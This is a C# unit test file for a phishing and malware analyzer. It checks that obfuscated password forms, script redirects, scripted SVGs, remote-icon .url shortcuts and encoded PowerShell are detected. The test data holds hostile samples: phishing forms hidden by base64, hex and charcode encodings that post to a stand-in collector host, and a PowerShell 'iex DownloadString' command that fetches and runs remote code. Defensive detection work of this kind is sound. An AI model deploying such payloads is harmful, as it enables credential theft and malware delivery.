using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Phishing pages arrive as files whose content only appears once a script has decoded it.</summary>
public sealed class HiddenContentTests
{
    private const string Form = "<form action=\"https://collect.phish-test.sbs/p\"><input type=\"password\"></form>";
    private const string Address = "https://collect.phish-test.sbs/login";

    public static TheoryData<string> HiddenForms => new()
    {
        $"document.write(atob(\"{B64(Form)}\"))",
        $"document.write(atob(atob('{B64(B64(Form))}')))",
        $"document.write(unescape('{Uri.EscapeDataString(Form)}'))",
        $"document.write(\"{string.Concat(Form.Select(ch => $"\\x{(int)ch:x2}"))}\")",
        $"document.write(`{string.Concat(Form.Select(ch => $"\\u{(int)ch:x4}"))}`)",
        $"document.write(String.fromCharCode({string.Join(", ", Form.Select(ch => (int)ch))}))",
        $"var frame = 'data:text/html;base64,{B64(Form)}'"
    };

    [Theory]
    [MemberData(nameof(HiddenForms))]
    public void PasswordForm_HiddenInAScript_IsFound(string script)
    {
        var result = Analyze("invoice.html", $"<html><body><script>{script}</script></body></html>");

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Contains(result.Findings, f => f.StartsWith("The page hides its password form"));
        Assert.Contains(result.Findings, f => f.Contains("sends what is entered to another site, 'collect.phish-test.sbs'"));
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.phish-test.sbs/p");
    }

    [Theory]
    [InlineData("<html><script>location.href = \"https://collect.phish-test.sbs/login\";</script></html>")]
    [InlineData("<html><script>window.location.replace('https://collect.phish-test.sbs/login')</script></html>")]
    [InlineData("<html><script>var u = atob('aHR0cHM6Ly9jb2xsZWN0LnBoaXNoLXRlc3Quc2JzL2xvZ2lu'); top.location = u;</script></html>")]
    [InlineData("<html><script>eval(atob('bG9jYXRpb24uYXNzaWduKCJodHRwczovL2NvbGxlY3QucGhpc2gtdGVzdC5zYnMvbG9naW4iKQ=='))</script></html>")]
    public void PageThatOnlyRedirectsWithAScript_IsFollowed(string html) =>
        Assert.Equal(Address, PageInspector.Inspect(html, new Uri("https://hacked.example/")).RefreshTarget);

    [Fact]
    public void ScriptOnAnOrdinaryPage_IsNotTakenForARedirect()
    {
        const string script = "<script>button.onclick = () => { location.href = \"/logout\"; }</script>";

        Assert.Null(PageInspector.Inspect($"<html>{script}<p>{new string('a', 300)}</p></html>", new Uri("https://shop.example/")).RefreshTarget);
        Assert.Null(PageInspector.Inspect($"<html>{script}<!--{new string('a', 20_000)}--></html>", new Uri("https://shop.example/")).RefreshTarget);
    }

    [Fact]
    public void OrdinaryEncodedData_IsNotSuspicious()
    {
        var icon = B64("<svg xmlns=\"http://www.w3.org/2000/svg\"><path d=\"M0 0h24v24H0z\"/></svg>");
        var picture = Convert.ToBase64String(Enumerable.Range(0, 3000).Select(i => (byte)(i * 7919 >> 3)).ToArray());
        var page = $"<html><title>Sign in</title><style>a{{background:url(data:image/svg+xml;base64,{icon})}}</style><img src=\"data:image/png;base64,{picture}\">" +
                   "<script>window.state = \"\\u003cdiv\\u003e\\u003cinput type=password\\u003e\\u003c/div\\u003e\"; // assets/javascripts/application/components/header</script>" +
                   "<a href=\"/search?q=%D0%BF%D1%80%D0%B8%D0%B2%D0%B5%D1%82\">x</a></html>";

        var result = Analyze("page.html", page);

        Assert.Equal((ThreatVerdict.Benign, 0), (result.Verdict, result.RiskScore));
    }

    [Theory]
    [InlineData("picture.svg", "<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\"><script>location='https://a.sbs/'</script></svg>", "SVG Image", "NL-YARA-021")]
    [InlineData("picture.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"go()\"/>", "SVG Image", "NL-YARA-021")]
    [InlineData("Scan.url", "[InternetShortcut]\r\nURL=file://203.0.113.9/share/scan.js\r\n", "Internet Shortcut", "NL-YARA-022")]
    [InlineData("Scan.url", "[InternetShortcut]\r\nURL=https://www.example.org/\r\nIconFile = \\\\203.0.113.9\\i\\a.ico\r\n", "Internet Shortcut", "NL-YARA-022")]
    public void FilesThatLookHarmless_AreFlaggedForWhatTheyDo(string name, string content, string type, string rule)
    {
        var result = Analyze(name, content);

        Assert.Equal(type, result.DetectedFileType);
        Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
        Assert.NotEmpty(AttackTechniqueMapper.Map([], [result]));
    }

    [Theory]
    [InlineData("logo.svg", "<svg xmlns=\"http://www.w3.org/2000/svg\"><title>Logo</title><path d=\"M0 0\"/></svg>")]
    [InlineData("Intranet.url", "[InternetShortcut]\r\nURL=https://www.example.org/\r\nIconFile=C:\\Windows\\System32\\url.dll\r\n")]
    public void OrdinaryPicturesAndShortcuts_AreBenign(string name, string content)
    {
        var result = Analyze(name, content);

        Assert.Empty(result.MatchedRules);
        Assert.Equal(ThreatVerdict.Benign, result.Verdict);
    }

    [Fact]
    public void AddressesInCalendarsAndWebArchives_AreComplete()
    {
        var calendar = Analyze("invite.ics", "BEGIN:VCALENDAR\r\nDESCRIPTION:Join https://collect.phish-test.s\r\n bs/login\r\nEND:VCALENDAR\r\n");
        var archive = Analyze("page.mht", $"MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=\"b\"\r\n\r\n--b\r\nContent-Type: text/html\r\nContent-Transfer-Encoding: base64\r\n\r\n{B64($"<a href=\"{Address}\">Open</a>")}\r\n--b--\r\n");

        Assert.All([calendar, archive], result => Assert.Contains(result.CarvedIocs, i => i.Value == Address));
        Assert.DoesNotContain(archive.Findings, f => f.Contains("hides"));
    }

    [Fact]
    public void EncodedPowerShell_ShowsWhereItDownloadsFrom()
    {
        var command = Convert.ToBase64String(Encoding.Unicode.GetBytes("iex (New-Object Net.WebClient).DownloadString('https://collect.phish-test.sbs/login')"));

        Assert.Contains(Analyze("run.bat", $"@echo off\r\npowershell -nop -enc {command}\r\n").CarvedIocs, i => i.Value == Address);
    }

    [Fact]
    public void HostileEncodings_TakeLittleTime()
    {
        var nested = Form;
        for (var i = 0; i < 12; i++)
        {
            nested = B64(nested);
        }

        string[] files =
        [
            new('A', 4_000_000), B64(new string('<', 3_000_000)), string.Concat(Enumerable.Repeat("%41", 1_300_000)), string.Concat(Enumerable.Repeat("\\x41'", 800_000)),
            string.Concat(Enumerable.Repeat("String.fromCharCode(1,2,3,4,5", 130_000)), $"\"{nested}\"", string.Concat(Enumerable.Repeat("location='", 1500))
        ];

        foreach (var file in files)
        {
            var started = Environment.TickCount64;
            Analyze("a.html", $"<html><script>{file}</script></html>");
            Assert.InRange(Environment.TickCount64 - started, 0, 10_000);
        }
    }

    private static StaticArtifactAnalysisResult Analyze(string name, string content) =>
        new StaticArtifactAnalyzer(new IocExtractor()).Analyze(name, Encoding.UTF8.GetBytes(content));

    private static string B64(string text) => Convert.ToBase64String(Encoding.UTF8.GetBytes(text));
}
